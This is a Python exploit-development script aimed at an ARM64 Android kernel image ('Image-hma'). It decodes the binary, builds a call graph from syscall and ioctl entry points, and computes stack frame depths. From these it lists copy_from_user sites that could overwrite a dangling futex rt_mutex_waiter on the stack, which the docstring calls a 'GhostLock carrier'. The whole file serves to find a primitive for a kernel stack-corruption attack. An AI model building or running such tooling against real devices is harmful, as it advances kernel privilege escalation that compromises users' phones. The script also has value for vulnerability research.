#!/usr/bin/env python3
"""Search Image-hma for stack copy_from_user call sites usable as a GhostLock
carrier on the device.

Criteria (device): waiter depth below syscall-entry SP is D_W = 0x1f0
(verified: SyS_futex.cfi 0xa0 + do_futex.cfi 0x220 - waiter@sp+0xd0).
A carrier is a syscall path whose copy_from_user destination is a stack buffer
at depth D_c = sum(frames) - b, with copy length L such that
   0x1f0 <= D_c <= 0x1f0 + L - 0x58
so the whole rt_mutex_waiter (0x58 bytes of used fields) lands inside the copy.
"""
import struct, sys, re
from collections import defaultdict, deque

BASE = 0xffffff8008080000
IMG = 'work/ota/Image-hma'
KS = 'work/ota/Image-hma.kallsyms'
COPY_FROM_USER = None
DW = 0x1f0
W_FIELDS = 0x58

def load_ks():
    syms = []
    for line in open(KS, errors='replace'):
        p = line.split()
        if len(p) < 3:
            continue
        try:
            a = int(p[0], 16)
        except ValueError:
            continue
        syms.append((a, p[1], p[2]))
    syms.sort()
    return syms

def main():
    global COPY_FROM_USER
    syms = load_ks()
    im = open(IMG, 'rb').read()
    n_insn = len(im) // 4
    words = struct.unpack('<%dI' % n_insn, im[:n_insn*4])

    # function entries: t/T symbols
    funcs = [(a, nm) for a, t, nm in syms if t in 'tT']
    func_idx = {a: i for i, (a, nm) in enumerate(funcs)}
    names = {a: nm for a, nm in funcs}
    for a, t, nm in syms:
        if nm == '__arch_copy_from_user':
            COPY_FROM_USER = a
    print('# copy_from_user =', hex(COPY_FROM_USER), file=sys.stderr)
    fstart = [f[0] for f in funcs]
    # function extent: next t/T symbol
    ext = {}
    for i, (a, nm) in enumerate(funcs):
        end = funcs[i+1][0] if i+1 < len(funcs) else BASE + len(im)
        ext[a] = end

    def off(va):
        return va - BASE

    def w(va):
        o = (va - BASE) // 4
        if o < 0 or o >= n_insn:
            return 0
        return words[o]

    def is_bl(ins):
        return (ins & 0xFC000000) == 0x94000000

    def bl_target(va, ins):
        imm = ins & 0x3FFFFFF
        if imm & 0x2000000:
            imm -= 0x4000000
        return va + imm * 4

    def frame_of(a):
        """Sum of sp adjustments in the prologue (first 24 insns, before first bl)."""
        total = 0
        for k in range(24):
            ins = w(a + 4*k)
            if ins == 0:
                break
            # stp x?, x?, [sp, #-imm]!  (pre-index, 64-bit)
            if (ins & 0xFFC00000) == 0xA9800000:
                imm7 = (ins >> 15) & 0x7f
                if imm7 & 0x40:          # sign-extend 7-bit
                    imm7 -= 0x80
                total += -imm7 * 8       # pre-index: sp += imm (negative grows frame)
                continue
            # sub sp, sp, #imm
            if (ins & 0xFFC003FF) == 0xD10003FF:
                total += (ins >> 10) & 0xfff
                continue
            # stop at the first branch/call (prologue is contiguous)
            if is_bl(ins) or (ins & 0x7C000000) == 0x14000000:
                break
        return total, None

    frames = {}
    for a, nm in funcs:
        frames[a], _ = frame_of(a)

    # ---- single pass over the whole image: decode bl edges and copy sites ----
    all_func_addrs = sorted(names)
    import bisect
    edges = defaultdict(list)
    copy_sites = []
    for o in range(n_insn):
        va = BASE + o*4
        ins = words[o]
        if is_bl(ins):
            t = bl_target(va, ins)
            if t in names:
                # containing function of the call site
                i = bisect.bisect_right(all_func_addrs, va) - 1
                if i >= 0:
                    edges[all_func_addrs[i]].append(t)
            if t == COPY_FROM_USER:
                copy_sites.append(va)
    print('# bl-edges built, copy_sites=%d' % len(copy_sites), file=sys.stderr)

    # roots: syscall bodies + ioctl handlers (indirect fops; base depth 0x110 =
    # SyS_ioctl 0x60 + do_vfs_ioctl 0xb0) so vendor ioctl chains are covered.
    roots = []
    for a, nm in funcs:
        if re.match(r'^(compat_)?(SyS_|__arm64_sys_)', nm):
            roots.append((a, frames[a]))
        elif re.search(r'(_ioctl|unlocked_ioctl)(\.cfi)?$', nm):
            roots.append((a, 0x110 + frames[a]))
    print('# roots=%d' % len(roots), file=sys.stderr)
    depth = {}
    dq = deque()
    for a, d0 in roots:
        if a not in depth or d0 < depth[a]:
            depth[a] = d0
            dq.append(a)
    while dq:
        cur = dq.popleft()
        for t in edges.get(cur, ()):
            nd = depth[cur] + frames[t]
            if t not in depth or nd < depth[t]:
                depth[t] = nd
                dq.append(t)
    print('# reachable funcs=%d' % len(depth), file=sys.stderr)
    for dbg in ('logger_ioctl.cfi','erecovery_write_event_user.cfi','SyS_ioctl.cfi','do_vfs_ioctl.cfi','SyS_futex.cfi','do_futex.cfi'):
        for a,nm in funcs:
            if nm==dbg:
                print('# DBG %-34s depth=%s frame=%s' % (nm, hex(depth[a]) if a in depth else None, hex(frames[a])), file=sys.stderr)

    hits = []
    for va in copy_sites:
        i = bisect.bisect_right(all_func_addrs, va) - 1
        if i < 0:
            continue
        a = all_func_addrs[i]
        nm = names[a]
        b = None
        n = None
        reg_sp = {}
        for k in range(1, 90):
            pva = va - 4*k
            if pva < a:
                break
            pi = w(pva)
            if (pi & 0xFF800000) == 0x91000000 and ((pi >> 5) & 0x1f) == 31:
                rd = pi & 0x1f
                reg_sp[rd] = (pi >> 10) & 0xfff
            elif (pi & 0xFFE0FFE0) == 0xAA0003E0:
                rd = pi & 0x1f
                rm = (pi >> 16) & 0x1f
                if rm in reg_sp:
                    reg_sp[rd] = reg_sp[rm]
            if (pi & 0xFF800000) == 0x52800000 or (pi & 0xFF800000) == 0xD2800000:
                rd = pi & 0x1f
                if rd == 2 and n is None and k < 12:
                    n = (pi >> 5) & 0xffff
            if (pi & 0xFFC003E0) == 0x320003E0 and (pi & 0x1f) == 2 and n is None and k < 12:
                n = 'imm-op'
            if (pi & 0xFFE0FFE0) == 0x2A0003E0 and (pi & 0x1f) == 2 and n is None and k < 12:
                n = 'var'
        if 0 in reg_sp:
            b = reg_sp[0]
        if b is None:
            continue
        d = depth.get(a)
        dc = (d - b) if d is not None else None
        hits.append((nm, va, b, n, d, dc))

    # report: const-length satisfying criterion; var-length promising
    good, var, other = [], [], []
    for nm, va, b, n, d, dc in hits:
        if dc is None:
            other.append((nm, va, b, n, d, dc))
            continue
        L = n if isinstance(n, int) else None
        if L is None:
            if dc <= DW + W_FIELDS and dc + 0x4000 >= DW + W_FIELDS:
                var.append((nm, va, b, n, d, dc))
            else:
                other.append((nm, va, b, n, d, dc))
            continue
        if DW <= dc <= DW + L - W_FIELDS:
            good.append((nm, va, b, n, d, dc))
        else:
            other.append((nm, va, b, n, d, dc))

    def fmt(rows):
        out = []
        for nm, va, b, n, d, dc in rows:
            out.append('  %-40s site=%#x b=%#x n=%s D=%s D_c=%s' %
                       (nm, va, b, n if n is not None else '?',
                        hex(d) if d is not None else '?',
                        hex(dc) if dc is not None else '?'))
        return '\n'.join(out)

    print('== statically reachable from a syscall AND const length fits ==')
    print(fmt(good))
    print('== statically reachable, VARIABLE length (user-controlled?) and D_c plausible ==')
    print(fmt(var))
    print('== all other copy_from_user sites (count=%d) ==' % len(other))
    print(fmt(other))

if __name__ == '__main__':
    main()
